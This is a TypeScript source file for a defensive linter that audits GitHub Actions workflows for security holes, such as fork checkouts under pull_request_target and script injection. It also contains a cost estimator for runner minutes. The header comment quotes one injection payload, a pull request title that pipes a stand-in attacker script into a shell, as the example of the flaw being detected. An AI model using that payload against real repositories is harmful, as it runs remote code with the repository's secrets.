// GitHub Actions workflows: the security holes, and the bill.
//
// Two tools over one parser. The workflow file is the same document either way,
// and both questions are answered from its structure.
//
// The linter leads with the two findings that are remote code execution rather
// than untidiness:
//
//   1. **`pull_request_target` plus a checkout of the pull request head.**
//      That trigger runs with the BASE repository's secrets and a writable
//      token, by design, so it can label and comment on forks. Checking out the
//      fork's code and then running it hands those secrets to anyone who opens
//      a pull request. This is the single most exploited Actions
//      misconfiguration and it looks like an ordinary CI workflow.
//   2. **Untrusted event data interpolated into `run:`.** A pull request title
//      of `"; curl attacker.sh | sh; #` is executed, because `${{ }}` is
//      substituted into the shell script BEFORE the shell sees it. The title,
//      the body, the branch name and the author are all attacker-controlled.
//
// And the two that quietly cost money and time: a job with no
// `timeout-minutes` inherits a six hour limit, and a workflow with no
// `concurrency` group runs every push to the same branch to completion.
//
// The billing side is a dated rate table, overridable, exactly as
// `llm-budget.ts` does it. The multipliers are the part people do not know:
// **Windows costs twice a Linux minute and macOS costs ten times**, so a
// three-platform matrix is not three times the cost, it is thirteen.

import { load } from "js-yaml";
import type { AnalysisResult, Finding, Severity, Lens } from "./findings";
import { parseParams } from "./redis-capacity";
import type { SpecSection } from "./spec-form";

const f = (
  id: string, severity: Severity, lens: Lens, title: string,
  resource: string, detail: string, fix: string, evidence?: string,
): Finding => ({ id, severity, lens, title, resource, detail, fix, evidence });

const isRecord = (v: unknown): v is Record<string, unknown> =>
  v !== null && typeof v === "object" && !Array.isArray(v);

// --- what an attacker controls ------------------------------------------------

/**
 * Event context values a person outside the repository can set.
 *
 * This list is the whole basis of the script-injection finding, so it is
 * conservative and explicit rather than a pattern. `github.event.pull_request.*`
 * as a prefix would sweep in `number` and `merged`, which are not attacker
 * text, and a finding on those would be noise.
 */
export const UNTRUSTED_CONTEXT = [
  "github.event.issue.title",
  "github.event.issue.body",
  "github.event.pull_request.title",
  "github.event.pull_request.body",
  "github.event.pull_request.head.ref",
  "github.event.pull_request.head.label",
  "github.event.pull_request.head.repo.default_branch",
  "github.event.comment.body",
  "github.event.review.body",
  "github.event.review_comment.body",
  "github.event.discussion.title",
  "github.event.discussion.body",
  "github.event.commits",
  "github.event.head_commit.message",
  "github.event.head_commit.author.name",
  "github.event.head_commit.author.email",
  "github.head_ref",
];

/** Refs that resolve to code the pull request author controls. */
const PR_HEAD_REFS = [
  "github.event.pull_request.head.sha",
  "github.event.pull_request.head.ref",
  "github.event.pull_request.merge_commit_sha",
  "github.head_ref",
  "refs/pull/",
];

export interface WorkflowJob {
  id: string;
  runsOn: string;
  timeoutMinutes?: number;
  permissions?: unknown;
  steps: Array<{ uses?: string; run?: string; with?: Record<string, unknown>; name?: string }>;
  strategy?: { matrix?: unknown; failFast?: unknown };
}

export interface Workflow {
  name?: string;
  triggers: string[];
  permissions?: unknown;
  concurrency?: unknown;
  envKeys: string[];
  jobs: WorkflowJob[];
}

const asString = (v: unknown): string => (typeof v === "string" ? v : "");

export const parseWorkflow = (doc: unknown): Workflow => {
  const d = isRecord(doc) ? doc : {};
  // `on` is the YAML 1.1 boolean `true`, which js-yaml parses as the KEY true
  // rather than the string "on". Reading only doc.on finds nothing and every
  // trigger-based rule goes silent on a valid workflow.
  const rawOn = d.on ?? (d as Record<string, unknown>)["true"];
  const triggers = Array.isArray(rawOn)
    ? rawOn.map(String)
    : isRecord(rawOn)
      ? Object.keys(rawOn)
      : typeof rawOn === "string" ? [rawOn] : [];

  const rawJobs = isRecord(d.jobs) ? d.jobs : {};
  const jobs: WorkflowJob[] = Object.entries(rawJobs).map(([id, body]) => {
    const b = isRecord(body) ? body : {};
    const strategy = isRecord(b.strategy) ? b.strategy : undefined;
    return {
      id,
      runsOn: Array.isArray(b["runs-on"]) ? (b["runs-on"] as unknown[]).map(String).join(", ") : asString(b["runs-on"]),
      timeoutMinutes: typeof b["timeout-minutes"] === "number" ? b["timeout-minutes"] : undefined,
      permissions: b.permissions,
      steps: (Array.isArray(b.steps) ? b.steps : []).filter(isRecord).map((s) => ({
        uses: asString(s.uses) || undefined,
        run: asString(s.run) || undefined,
        name: asString(s.name) || undefined,
        with: isRecord(s.with) ? s.with : undefined,
      })),
      strategy: strategy === undefined ? undefined : { matrix: strategy.matrix, failFast: strategy["fail-fast"] },
    };
  });

  return {
    name: asString(d.name) || undefined,
    triggers,
    permissions: d.permissions,
    concurrency: d.concurrency,
    envKeys: isRecord(d.env) ? Object.keys(d.env) : [],
    jobs,
  };
};

/** Every `${{ ... }}` expression in a string. */
export const expressions = (text: string): string[] =>
  [...text.matchAll(/\$\{\{([^}]*)\}\}/g)].map((m) => m[1].trim());

/** Whether a `uses:` reference is pinned to a full commit SHA. */
export const isPinnedToSha = (uses: string): boolean => /@[0-9a-f]{40}$/i.test(uses);

/** A local or Docker action, neither of which is a third-party tag. */
const isLocalOrDocker = (uses: string): boolean =>
  uses.startsWith("./") || uses.startsWith("docker://");

export function lintWorkflow(input: string): AnalysisResult {
  if (input.trim() === "") {
    return { verdict: { ok: false, title: "Nothing to check", detail: "Paste a GitHub Actions workflow file." }, findings: [] };
  }

  let doc: unknown;
  try {
    doc = load(input);
  } catch (error) {
    return {
      verdict: { ok: false, title: "Could not parse the YAML", detail: error instanceof Error ? error.message : "The document did not parse." },
      findings: [],
    };
  }

  const wf = parseWorkflow(doc);
  const findings: Finding[] = [];
  const push = (x: Finding) => { if (!findings.some((y) => y.id === x.id && y.resource === x.resource)) findings.push(x); };

  if (wf.jobs.length === 0) {
    return {
      verdict: { ok: false, title: "No jobs found", detail: "A workflow needs a jobs block. Check the indentation." },
      findings: [],
    };
  }

  const dangerousTrigger = wf.triggers.find((t) => t === "pull_request_target" || t === "workflow_run");

  for (const job of wf.jobs) {
    for (const [index, step] of job.steps.entries()) {
      const where = `${job.id} step ${index + 1}${step.name ? ` (${step.name})` : ""}`;

      // 1. pull_request_target checking out the fork's code.
      if (dangerousTrigger !== undefined && step.uses?.startsWith("actions/checkout") === true) {
        const ref = asString(step.with?.ref);
        if (PR_HEAD_REFS.some((r) => ref.includes(r))) {
          push(f(
            "GHA-PR-TARGET-CHECKOUT", "critical", "security",
            `${dangerousTrigger} checks out the pull request head, which runs untrusted code with your secrets`,
            where,
            `${dangerousTrigger} runs in the context of the BASE repository, so it has your secrets and a writable token by design. Checking out the fork's ref and then running anything from it, a build, a test, an install script, hands those secrets to whoever opened the pull request. No approval is required for a first-time contributor on this trigger.`,
            "Split it in two: a pull_request workflow that builds untrusted code with no secrets, and a pull_request_target workflow that only reads the result and never checks out the head. If you must combine them, gate on an environment that requires a reviewer.",
            `ref: ${ref}`,
          ));
        }
      }

      // 2. Script injection through untrusted event data.
      if (step.run !== undefined) {
        const used = expressions(step.run).filter((e) => UNTRUSTED_CONTEXT.some((u) => e.includes(u)));
        if (used.length > 0) {
          push(f(
            "GHA-SCRIPT-INJECTION", "critical", "security",
            `Untrusted event data is interpolated into a shell script: ${used.join(", ")}`,
            where,
            "The expression is substituted into the script before the shell runs it, so the value becomes part of the command. A pull request title, a branch name or an issue body is written by anyone, and a title containing a semicolon and a command executes that command with the runner's token.",
            "Pass it through the environment instead, which the shell never re-parses: set env: TITLE: ${{ github.event.pull_request.title }} and use \"$TITLE\" in the script, quoted.",
            used.join(", "),
          ));
        }
      }

      // 3. Third-party actions pinned by a movable ref.
      if (step.uses !== undefined && !isLocalOrDocker(step.uses)) {
        const [repo] = step.uses.split("@");
        const owner = repo.split("/")[0];
        const firstParty = owner === "actions" || owner === "github";
        if (!isPinnedToSha(step.uses) && !firstParty) {
          push(f(
            "GHA-UNPINNED-ACTION", "high", "security",
            `${step.uses} is pinned to a movable ref rather than a commit`,
            where,
            "A tag is a pointer the action's author can move, and a compromised or retagged action runs with whatever the job has: the token, the secrets, and the checked-out source. This is how the tj-actions/changed-files compromise reached thousands of repositories at once.",
            `Pin to a full 40 character SHA and put the version in a comment: uses: ${repo}@<sha> # ${step.uses.split("@")[1] ?? "v1"}. Dependabot updates SHA pins.`,
            step.uses,
          ));
        }
        if (!firstParty && /@(main|master|HEAD)$/.test(step.uses)) {
          push(f(
            "GHA-ACTION-ON-BRANCH", "critical", "security",
            `${step.uses} tracks a branch, so it runs whatever was pushed last`,
            where,
            "A tag at least implies a release. A branch is whatever its author committed most recently, with no review and no version, and it changes under you between two runs of the same workflow.",
            "Pin to a commit SHA.",
          ));
        }
      }

      // 4. checkout leaves the token in .git/config by default.
      if (step.uses?.startsWith("actions/checkout") === true) {
        const persist = step.with?.["persist-credentials"];
        if (persist === undefined || persist === true) {
          push(f(
            "GHA-PERSIST-CREDENTIALS", "medium", "security",
            "actions/checkout leaves the token in .git/config",
            where,
            "persist-credentials defaults to true, so the GITHUB_TOKEN is written into the working copy. Any later step, including a third-party action or a build script, can read it out of the file whether or not it was given the token.",
            "Set persist-credentials: false unless a later step genuinely pushes with it.",
          ));
        }
      }
    }

    // 5. No timeout: the default is six hours.
    if (job.timeoutMinutes === undefined) {
      push(f(
        "GHA-NO-TIMEOUT", "high", "cost",
        `Job ${job.id} has no timeout-minutes, so it inherits the six hour limit`,
        job.id,
        "A hung test, a prompt waiting on input or a network call with no deadline runs for 360 minutes before GitHub stops it. On a macOS runner at the ten times multiplier that is 3,600 billable minutes for one stuck job.",
        "Set timeout-minutes to a little over the job's normal duration. Ten to twenty minutes suits most build jobs.",
      ));
    }

    // 6. fail-fast on a matrix hides which platforms failed.
    if (job.strategy?.matrix !== undefined && job.strategy.failFast === undefined) {
      push(f(
        "GHA-MATRIX-FAIL-FAST", "info", "reliability",
        `Job ${job.id} has a matrix and fail-fast defaults to true`,
        job.id,
        "The first failing combination cancels the rest, so a run tells you that something broke on one platform and nothing about the others. That turns one debugging cycle into several.",
        "Set fail-fast: false when you want the full picture, and leave it true when the matrix is large and you are optimising for feedback speed.",
      ));
    }
  }

  // 7. Permissions default to the repository setting, often write.
  const anyJobPermissions = wf.jobs.some((j) => j.permissions !== undefined);
  if (wf.permissions === undefined && !anyJobPermissions) {
    push(f(
      "GHA-NO-PERMISSIONS", "high", "security",
      "No permissions block, so the token gets the repository default",
      "workflow",
      "On older repositories and organisations that default is read and write for every scope, which means a compromised dependency in any step can push commits, publish packages or approve pull requests. The default is per repository, so a workflow that is safe in one is not in the next.",
      "Declare the minimum at the top: permissions: contents: read, then add exactly what a job needs at the job level.",
    ));
  }

  // 8. No concurrency group.
  if (wf.concurrency === undefined) {
    push(f(
      "GHA-NO-CONCURRENCY", "medium", "cost",
      "No concurrency group, so every push runs to completion",
      "workflow",
      "Three pushes to a branch in five minutes start three full runs, and the first two are already irrelevant. On a matrix across platforms that is the multiplier applied to work nobody will look at.",
      "Add a group keyed to the ref with cancel-in-progress: true. Leave it false on anything that deploys, where cancelling half way is worse than running twice.",
    ));
  }

  // 9. Secrets in workflow-level env reach every step.
  const secretEnv = wf.envKeys.length > 0 && isRecord((doc as Record<string, unknown>).env)
    ? Object.entries((doc as Record<string, unknown>).env as Record<string, unknown>)
      .filter(([, v]) => typeof v === "string" && v.includes("secrets."))
      .map(([k]) => k)
    : [];
  if (secretEnv.length > 0) {
    push(f(
      "GHA-WORKFLOW-LEVEL-SECRETS", "high", "security",
      `${secretEnv.join(", ")} put a secret in the workflow environment, so every step can read it`,
      "env",
      "A workflow-level env applies to every job and every step, including third-party actions you did not write. A secret only one step needs should not be readable by the twelve that do not.",
      "Move it to the step that uses it.",
    ));
  }

  // 10. Both push and pull_request with no branch filter: every PR runs twice.
  const rawOn = (doc as Record<string, unknown>)?.on ?? (doc as Record<string, unknown>)?.["true"];
  if (wf.triggers.includes("push") && wf.triggers.includes("pull_request") && isRecord(rawOn)) {
    const pushCfg = rawOn.push;
    const hasBranchFilter = isRecord(pushCfg) && (pushCfg.branches !== undefined || pushCfg["branches-ignore"] !== undefined);
    if (!hasBranchFilter) {
      push(f(
        "GHA-DOUBLE-RUN", "medium", "cost",
        "push and pull_request with no branch filter on push, so every pull request runs twice",
        "on",
        "A push to a branch that has an open pull request fires both triggers, and both run the whole workflow. The bill and the queue both double, and the two runs are indistinguishable in the checks list.",
        "Filter the push trigger to the branches you actually merge into: on: push: branches: [main].",
      ));
    }
  }

  const panel: string[] = [];
  panel.push(`Workflow   ${wf.name ?? "(unnamed)"}`);
  panel.push(`Triggers   ${wf.triggers.join(", ") || "(none)"}`);
  panel.push(`Permissions ${wf.permissions === undefined ? "repository default" : JSON.stringify(wf.permissions)}`);
  panel.push(`Concurrency ${wf.concurrency === undefined ? "(none)" : "set"}`);
  panel.push("");
  for (const job of wf.jobs) {
    panel.push(`job ${job.id}`);
    panel.push(`  runs-on   ${job.runsOn || "(unset)"}`);
    panel.push(`  timeout   ${job.timeoutMinutes !== undefined ? `${job.timeoutMinutes} min` : "none, so 360 min"}`);
    panel.push(`  steps     ${job.steps.length}`);
    for (const s of job.steps) {
      if (s.uses !== undefined) {
        panel.push(`    uses ${s.uses}${isPinnedToSha(s.uses) ? "  [pinned]" : ""}`);
      } else if (s.run !== undefined) {
        panel.push(`    run  ${s.run.split("\n")[0].slice(0, 50)}`);
      }
    }
    panel.push("");
  }

  const criticals = findings.filter((x) => x.severity === "critical").length;
  return {
    verdict: {
      ok: true,
      title: criticals > 0
        ? `${criticals} problem${criticals === 1 ? "" : "s"} that let someone else run code with your secrets`
        : findings.some((x) => x.severity === "high")
          ? `${wf.jobs.length} job${wf.jobs.length === 1 ? "" : "s"}, with something worth fixing`
          : `${wf.jobs.length} job${wf.jobs.length === 1 ? "" : "s"}, nothing serious found`,
      detail: `Triggers: ${wf.triggers.join(", ") || "none"}. ${wf.jobs.reduce((n, j) => n + j.steps.length, 0)} steps across ${wf.jobs.length} job${wf.jobs.length === 1 ? "" : "s"}.`,
    },
    findings,
    formatted: panel.join("\n"),
    formattedLabel: "Structure",
  };
}

// --- the bill ----------------------------------------------------------------

/** The date the rates below were last checked against GitHub's published pricing. */
export const GHA_PRICING_CHECKED = "2026-08-17";

export interface RunnerFacts {
  id: string;
  label: string;
  /** Minutes charged against the included allowance, per wall-clock minute. */
  multiplier: number;
  /** Published price per minute in USD for a standard runner. */
  perMinute: number;
}

/**
 * Standard runners. The multiplier is the number people do not know, and it is
 * the reason a three-platform matrix costs thirteen times a Linux run rather
 * than three.
 */
export const RUNNERS: RunnerFacts[] = [
  { id: "linux", label: "Linux, 2 core", multiplier: 1, perMinute: 0.008 },
  { id: "windows", label: "Windows, 2 core", multiplier: 2, perMinute: 0.016 },
  { id: "macos", label: "macOS, 3 or 4 core", multiplier: 10, perMinute: 0.08 },
];

/** Included minutes per month by plan, for private repositories. */
export const PLANS: Array<{ id: string; label: string; included: number }> = [
  { id: "free", label: "Free", included: 2000 },
  { id: "pro", label: "Pro", included: 3000 },
  { id: "team", label: "Team", included: 3000 },
  { id: "enterprise", label: "Enterprise Cloud", included: 50000 },
  { id: "public", label: "Public repository", included: Infinity },
];

export const findRunner = (id: string): RunnerFacts => RUNNERS.find((r) => r.id === id) ?? RUNNERS[0];
export const findPlan = (id: string): { id: string; label: string; included: number } =>
  PLANS.find((p) => p.id === id) ?? PLANS[0];

const num = (p: Map<string, string>, key: string, fallback: number): number => {
  const raw = (p.get(key) ?? "").trim();
  if (raw === "") return fallback;
  const n = Number(raw.replace(/[, _]/g, ""));
  return Number.isFinite(n) ? n : fallback;
};
const str = (p: Map<string, string>, k: string, d: string): string => (p.get(k) ?? d).trim();
const int = (n: number): string => Math.round(n).toLocaleString("en-US");
const money = (n: number): string =>
  n < 10 ? `$${n.toFixed(2)}` : `$${Math.round(n).toLocaleString("en-US")}`;

export function estimateActionsCost(input: string): AnalysisResult {
  if (input.trim() === "") {
    return { verdict: { ok: false, title: "Nothing to estimate", detail: "Describe the runs and the runners." }, findings: [] };
  }

  const p = parseParams(input);
  const plan = findPlan(str(p, "plan", "team"));
  const runsPerMonth = Math.max(0, num(p, "runs-per-month", 600));
  const jobsPerRun = Math.max(1, num(p, "jobs-per-run", 3));
  const minutesPerJob = Math.max(0, num(p, "minutes-per-job", 4));
  const runner = findRunner(str(p, "runner", "linux"));
  const ownRate = num(p, "rate-override", 0);

  const findings: Finding[] = [];

  // Billing rounds UP per job, not per run and not per workflow.
  const billedPerJob = Math.max(1, Math.ceil(minutesPerJob));
  const wallMinutes = runsPerMonth * jobsPerRun * billedPerJob;
  const chargedMinutes = wallMinutes * runner.multiplier;
  const rate = ownRate > 0 ? ownRate : runner.perMinute;

  const overage = plan.included === Infinity ? 0 : Math.max(0, chargedMinutes - plan.included);
  const cost = overage * rate;

  if (minutesPerJob > 0 && minutesPerJob < 1) {
    findings.push(f(
      "GHA-ROUNDING", "high", "cost",
      `Each job is rounded up from ${minutesPerJob} minutes to 1`,
      "billing",
      "Rounding is per JOB, not per run and not per workflow. A workflow of ten twenty-second jobs bills as ten minutes, not as four. Short parallel jobs are the most expensive shape there is.",
      "Combine trivial jobs into one, or accept the floor. Splitting a job to parallelise it below a minute each costs more than it saves.",
      `${int(runsPerMonth * jobsPerRun)} jobs a month, each billed at a 1 minute minimum`,
    ));
  }

  if (runner.multiplier > 1) {
    const asLinux = wallMinutes;
    findings.push(f(
      "GHA-MULTIPLIER", "high", "cost",
      `${runner.label} minutes count ${runner.multiplier} times against the allowance`,
      runner.id,
      `${int(wallMinutes)} wall-clock minutes are charged as ${int(chargedMinutes)}. This multiplier applies to the included allowance and to the per-minute price, so it is not a discount that disappears at scale.`,
      `The same work on Linux would be ${int(asLinux)} charged minutes. Reserve ${runner.label} for the jobs that genuinely need that platform, and run linting, unit tests and builds on Linux.`,
      `${int(wallMinutes)} x ${runner.multiplier} = ${int(chargedMinutes)}`,
    ));
  }

  if (plan.included !== Infinity && chargedMinutes > plan.included) {
    findings.push(f(
      "GHA-OVER-ALLOWANCE", "high", "cost",
      `${int(chargedMinutes)} charged minutes against ${int(plan.included)} included on ${plan.label}`,
      plan.id,
      `That is ${int(overage)} minutes of overage, at ${money(rate)} a minute.`,
      "Cut the wasted runs first: a concurrency group cancels superseded runs, a push branch filter stops every pull request running twice, and a timeout stops a hung job billing for six hours.",
      `${money(cost)} a month`,
    ));
  } else if (plan.included !== Infinity) {
    findings.push(f(
      "GHA-WITHIN-ALLOWANCE", "info", "cost",
      `${int(chargedMinutes)} charged minutes, inside the ${int(plan.included)} included on ${plan.label}`,
      plan.id,
      `Headroom is ${int(plan.included - chargedMinutes)} minutes, which is ${(((plan.included - chargedMinutes) / plan.included) * 100).toFixed(0)}% of the allowance.`,
      "Nothing to do. Note that adding a Windows leg doubles these minutes and a macOS leg multiplies them by ten.",
    ));
  }

  if (plan.id === "public") {
    findings.push(f(
      "GHA-PUBLIC-FREE", "info", "cost",
      "Standard runners are free on public repositories",
      "public",
      "There is no minute charge at all for standard runners on a public repository. Larger runners are billed even there, and they do not draw on any included allowance.",
      "The figures above are for comparison only.",
    ));
  }

  findings.push(f(
    "GHA-RATES-DATED", "info", "cost",
    `Rates come from a table checked on ${GHA_PRICING_CHECKED}`,
    "pricing",
    "This page is static and cannot look up current pricing, so the built-in figures are a dated snapshot rather than a feed. Larger runners are priced per configuration and are not modelled here at all.",
    `Enter rate-override to use the number on your own invoice. ${runner.label} is listed at ${money(runner.perMinute)} per minute.`,
  ));

  const panel = [
    `Plan              ${plan.label}${plan.included === Infinity ? "" : `, ${int(plan.included)} minutes included`}`,
    `Runner            ${runner.label}, ${runner.multiplier}x multiplier`,
    "",
    `Runs per month    ${int(runsPerMonth)}`,
    `Jobs per run      ${int(jobsPerRun)}`,
    `Minutes per job   ${minutesPerJob}, billed as ${billedPerJob} (rounded up per job)`,
    `${"-".repeat(18)}${"-".repeat(14)}`,
    `Wall minutes      ${int(wallMinutes)}`,
    `Charged minutes   ${int(chargedMinutes)}`,
    `Included          ${plan.included === Infinity ? "unlimited" : int(plan.included)}`,
    `Overage           ${int(overage)}`,
    `Cost              ${plan.included === Infinity ? "$0.00" : money(cost)} at ${money(rate)} per minute`,
  ];

  return {
    verdict: {
      ok: true,
      title: plan.included === Infinity
        ? `${int(chargedMinutes)} charged minutes, free on a public repository`
        : overage > 0
          ? `${money(cost)} a month in overage`
          : `Inside the allowance, ${int(chargedMinutes)} of ${int(plan.included)} minutes`,
      detail: `${int(wallMinutes)} wall-clock minutes become ${int(chargedMinutes)} charged at the ${runner.multiplier}x ${runner.label} multiplier, with each job rounded up to a whole minute.`,
    },
    findings,
    formatted: panel.join("\n"),
    formattedLabel: "Estimate",
  };
}

export const ACTIONS_COST_SECTIONS: SpecSection[] = [
  {
    legend: "Your plan",
    fields: [
      {
        name: "plan", label: "GitHub plan", type: "select", value: "team",
        options: PLANS.map((x) => ({ value: x.id, label: x.label })),
        hint: "Included minutes apply to private repositories. Standard runners are free on public ones.",
      },
    ],
  },
  {
    legend: "The workload",
    fields: [
      { name: "runs-per-month", label: "Workflow runs per month", type: "number", min: 0, value: 600 },
      { name: "jobs-per-run", label: "Jobs per run", type: "number", min: 1, value: 3 },
      {
        name: "minutes-per-job", label: "Minutes per job", type: "number", min: 0, value: 4,
        hint: "Billing rounds UP per job, so ten twenty-second jobs bill as ten minutes and not as four.",
      },
    ],
  },
  {
    legend: "Runner",
    fields: [
      {
        name: "runner", label: "Runner", type: "select", value: "linux",
        options: RUNNERS.map((r) => ({ value: r.id, label: `${r.label} (${r.multiplier}x)` })),
        hint: "Windows costs twice a Linux minute and macOS ten times, against both the allowance and the price.",
      },
      {
        name: "rate-override", label: "Rate per minute, if different", type: "number", min: 0, placeholder: "from your invoice",
        hint: "The built-in table is dated. Your invoice is what matters.",
      },
    ],
  },
];
